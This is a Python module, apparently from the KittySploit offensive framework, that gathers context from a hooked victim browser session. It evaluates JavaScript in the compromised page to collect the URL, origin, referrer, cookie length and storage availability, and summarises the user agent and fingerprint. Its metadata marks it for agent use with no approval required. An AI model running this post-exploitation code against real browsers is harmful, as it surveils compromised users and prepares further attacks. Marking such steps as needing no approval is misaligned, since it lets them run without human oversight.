#!/usr/bin/env python3
# -*- coding: utf-8 -*-

"""Browser session metadata for post -i browser flows."""

from kittysploit import *
from lib.post.browser.session import BrowserSessionMixin


class Module(Post, BrowserSessionMixin):
    __info__ = {
        "name": "Browser Session Context",
        "description": "Summarize the active KittyBrowser hook session (UA, platform, fingerprint)",
        "author": "KittySploit Team",
        "session_type": SessionType.BROWSER,
        "tags": ["browser", "gather", "post"],
        "agent": {"risk": "passive", "approval_required": False, "produces": ["tech_hints"]},
    }

    def check(self):
        return self.browser_check()

    def run(self):
        info = self.browser_session_info()
        payload = self.browser_js_eval(
            "JSON.stringify({href: location.href, origin: location.origin, referrer: document.referrer, "
            "cookie_len: document.cookie.length, storage: !!window.localStorage})"
        )
        print_info("=" * 80)
        print_status("Browser session context")
        for key, val in info.items():
            if val:
                print_info(f"  {key}: {val}")
        if payload:
            print_info(f"  page: {str(payload)[:500]}")
        print_success("Browser session context complete")
        return True